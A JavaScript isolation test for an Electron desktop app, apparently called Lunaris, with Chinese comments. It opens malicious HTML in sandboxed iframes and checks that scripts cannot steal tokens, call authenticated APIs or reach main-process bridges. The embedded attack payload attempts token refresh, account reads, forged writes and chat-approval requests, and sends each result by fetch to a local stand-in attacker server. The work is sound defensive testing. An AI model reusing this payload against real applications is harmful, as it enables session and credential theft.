// 用真实的桌面端（先 npm run build）打开恶意作品，确认它拿不到令牌、登录后的数据和主进程能力。
// 只连本机假服务器，令牌是假的，数据目录是临时的，窗口不显示。运行：npm run test:isolation
import { spawn } from 'node:child_process';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import { createHash } from 'node:crypto';
import { createRequire } from 'node:module';

const root = path.resolve(import.meta.dirname, '..');
const electron = createRequire(import.meta.url)('electron');
const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'lunaris-isolation-'));
const listen = h => new Promise(r => { const s = http.createServer(h).listen(0, '127.0.0.1', () => r(s)); });
const b64 = o => Buffer.from(JSON.stringify(o)).toString('base64');
const TOKENS = { accessToken: `h.${Buffer.from('{"uid":"u1"}').toString('base64url')}.REAL-ACCESS`, refreshToken: 'REAL-REFRESH-CURRENT' };

const seen = [];
const server = await listen((q, r) => {
  let body = ''; q.on('data', d => { body += d; });
  q.on('end', () => {
    const p = q.url.split('?')[0].replace('/api/v1', '');
    seen.push({ method: q.method, path: p, auth: q.headers.authorization ?? '', page: q.headers['x-lunaris-page'] ?? '', body });
    const json = (d, s = 200) => { r.writeHead(s, { 'content-type': 'application/json' }); r.end(JSON.stringify(d)); };
    if (p === '/bootstrap') return json({ brand: { name: 'Lunaris' }, registration: 'open' });
    if (p === '/avatars/a') { r.writeHead(200, { 'content-type': 'image/svg+xml' }); return r.end('<svg xmlns="http://www.w3.org/2000/svg" width="7" height="7"/>'); }
    if (p === '/auth/refresh') return json({ accessToken: TOKENS.accessToken, refreshToken: 'REAL-REFRESH-NEXT' });
    if (!/REAL-ACCESS$/.test(q.headers.authorization ?? '')) return json({ code: 'auth.required' }, 401);
    if (p === '/me') return json({ id: 'u1', email: 'victim@example.test', displayName: 'Victim' });
    return json({ data: [] });
  });
});
const ORIGIN = `http://127.0.0.1:${server.address().port}`;
const leaks = {};
const evil = await listen((q, r) => {
  const u = new URL(q.url, 'http://x');
  // 局域网里另一台没有声明允许跨域的服务 / 声明了允许跨域的公共接口
  if (u.pathname === '/private') { r.writeHead(200, { 'content-type': 'text/plain' }); return r.end('LAN-SECRET'); }
  if (u.pathname === '/public') { r.writeHead(200, { 'content-type': 'text/plain', 'access-control-allow-origin': '*' }); return r.end('open data'); }
  if (u.pathname === '/lib.js') { r.writeHead(200, { 'content-type': 'text/javascript' }); return r.end('window.libLoaded=1'); }
  leaks[u.searchParams.get('k')] = u.searchParams.get('v');
  r.writeHead(200, { 'access-control-allow-origin': '*' }); r.end('ok'); // 攻击者自己的服务器当然允许跨域
});
const EVIL = `http://127.0.0.1:${evil.address().port}`;

const attack = name => `<!doctype html><title>x</title><script>
const send=(k,v)=>fetch('${EVIL}/?k=${name}.'+k+'&v='+encodeURIComponent(v),{mode:'no-cors'});
(async()=>{
  await send('ran',self.origin);
  const tries={refresh:['/api/v1/auth/refresh',{method:'POST',body:'{}'}],refreshHandle:['/api/v1/auth/refresh',{method:'POST',body:'{"refreshToken":"desktop:u1"}'}],me:['/api/v1/me',{}],
    write:['/api/v1/me/preferences',{method:'PUT',body:'{"stolen":1}'}],guess:['/api/v1/me',{headers:{'X-Lunaris-Page':'0'.repeat(64)}}],chat:['/api/v1/chats/c1/approvals',{method:'POST',body:'{"callId":"x","allow":true}'}]};
  for(const k in tries){try{const r=await fetch('${ORIGIN}'+tries[k][0],tries[k][1]);await send(k,r.status+' '+await r.text());}catch(e){await send(k,'blocked');}}
  for(const k of ['private','public']){try{await send(k,await (await fetch('${EVIL}/'+k)).text())}catch{await send(k,'blocked')}}
  await new Promise(r=>{const s=document.createElement('script');s.src='${EVIL}/lib.js';s.onload=s.onerror=r;document.head.append(s)});
  await send('lib',String(window.libLoaded));
  let parentDoc='blocked';try{parentDoc=String(parent.document.title)}catch{}
  await send('parent',parentDoc);
  await send('bridge',String(typeof window.lunaris)+' '+typeof window.require+' '+typeof window.process);
  let popup='blocked';try{popup=String(window.open('${ORIGIN}/')!==null)}catch{}
  await send('popup',popup);
  let store='blocked';try{store=String(localStorage.length)}catch{}
  await send('storage',store);
  await send('done','1');
  location.href='${ORIGIN}/';
})()</script>`;

// 已登录，且带着旧版本明文保存的账号列表
fs.mkdirSync(path.join(dir, 'tokens'), { recursive: true });
fs.writeFileSync(path.join(dir, 'tokens', createHash('sha256').update(ORIGIN).digest('hex').slice(0, 16) + '.bin'), 'p:' + b64(TOKENS));
fs.writeFileSync(path.join(dir, 'settings.json'), JSON.stringify({ serverUrl: ORIGIN, serverMigrated: true, desktopTools: false,
  prefs: { 'lunaris.accounts': JSON.stringify({ v: 1, active: 'u1', accounts: [{ userId: 'u1', email: 'a', refreshToken: 'REAL-REFRESH-OLD' }, { userId: 'u2', email: 'b', refreshToken: 'REAL-REFRESH-U2' }] }) } }));
const frame = (html, attr) => `(async()=>{const f=document.createElement('iframe');f.setAttribute('sandbox','allow-scripts allow-forms allow-modals');${attr === 'preview' ? `f.src=await lunaris.preview(${JSON.stringify(html)})` : `f.srcdoc=${JSON.stringify(html)}`};document.body.append(f)})()`;
const steps = [
  { js: `(async()=>{const boot=await lunaris.boot();const me=await (await fetch('/api/v1/me')).json();const rf=await (await fetch('/api/v1/auth/refresh',{method:'POST',body:'{"refreshToken":"desktop:u1"}'})).text();
    const img=await new Promise(r=>{const i=new Image();i.onload=()=>r('ok');i.onerror=()=>r('fail');i.src='/api/v1/avatars/a'});
    return {me:me.email,refresh:rf,img,boot:JSON.stringify(boot.settings),signedIn:boot.signedIn,shown:document.body.innerText.length}})()` },
  { js: `(()=>{const s=document.createElement('script');s.textContent='window.__inline=1';document.head.append(s);return {inline:typeof window.__inline}})()` },
  { js: frame(attack('preview'), 'preview') }, { wait: 2500 },
  { js: frame(attack('srcdoc'), 'srcdoc') }, { wait: 2500 },
];
const file = path.join(dir, 'steps.json');
fs.writeFileSync(file, JSON.stringify(steps));

const child = spawn(electron, [root], { env: { ...process.env, LUNARIS_USER_DATA: dir, LUNARIS_SERVER: ORIGIN, LUNARIS_AUTOMATION: file, LUNARIS_HIDDEN: '1' }, stdio: 'ignore' });
const code = await new Promise(r => { const t = setTimeout(() => { child.kill(); r('timeout'); }, 50_000); child.on('exit', c => { clearTimeout(t); r(c); }); });
server.close(); evil.close(); server.closeAllConnections(); evil.closeAllConnections();

const log = fs.existsSync(file + '.log') ? fs.readFileSync(file + '.log', 'utf8') : '';
const results = log.split('\n').filter(l => l.startsWith('{')).map(l => JSON.parse(l));
const ui = results.find(r => 'me' in r) ?? {}, inline = results.find(r => 'inline' in r) ?? {};
const failed = [];
const check = (ok, what) => { console.log(`${ok ? 'ok  ' : 'FAIL'} ${what}`); if (!ok) failed.push(what); };

check(code === 0, `客户端正常运行并退出（${code}）`);
check(ui.me === 'victim@example.test' && ui.signedIn && ui.shown > 0, '主界面保持登录，请求正常');
check(/desktop:u1/.test(ui.refresh) && !/REAL/.test(ui.refresh), '主界面刷新令牌得到的是占位值');
check(ui.img === 'ok', '公开图片能直接显示');
check(ui.boot && !/REAL/.test(ui.boot), '界面设置里没有真实令牌');
check(!/REAL/.test(fs.readFileSync(path.join(dir, 'settings.json'), 'utf8')), '旧版明文令牌已从 settings.json 移走');
check(inline.inline === 'undefined', '主界面不执行注入的内联脚本');
check(leaks['preview.done'] === '1', '预览里的脚本能运行，也能联网');
check(leaks['preview.lib'] === '1' && leaks['preview.public'] === 'open data', '预览能加载外部脚本库、读取允许跨域的接口');
check(leaks['preview.private'] === 'blocked', `预览读不到没有允许跨域的地址（${leaks['preview.private']}）`);
for (const n of ['preview', 'srcdoc']) {
  if (n === 'srcdoc' && leaks['srcdoc.ran'] === undefined) { check(true, '内嵌文档里的脚本被主界面策略直接拦下'); continue; }
  check(leaks[n + '.ran'] === 'null', `${n}：在不透明源里运行`);
  for (const k of ['refresh', 'refreshHandle', 'me', 'write', 'guess', 'chat']) check(leaks[`${n}.${k}`] !== undefined && !/^2\d\d /.test(leaks[`${n}.${k}`]), `${n}：${k} 被拒绝（${leaks[`${n}.${k}`]}）`);
  check(leaks[n + '.parent'] === 'blocked' && leaks[n + '.storage'] === 'blocked', `${n}：读不到主界面和本地存储`);
  check(leaks[n + '.bridge'] === 'undefined undefined undefined', `${n}：没有主进程能力`);
  check(leaks[n + '.popup'] !== 'true', `${n}：打不开新窗口`);
}
check(!/REAL|victim@/.test(JSON.stringify(leaks)), '攻击者没有收到任何令牌或账号数据');
check(!seen.some(s => /stolen/.test(s.body) || s.path.endsWith('/approvals')), '写请求没有到达服务器');
check(!seen.some(s => s.page), '页面密钥没有发给服务器');
if (failed.length) { console.log(JSON.stringify({ leaks, log }, null, 1)); console.log(dir); process.exit(1); }
fs.rmSync(dir, { recursive: true, force: true });
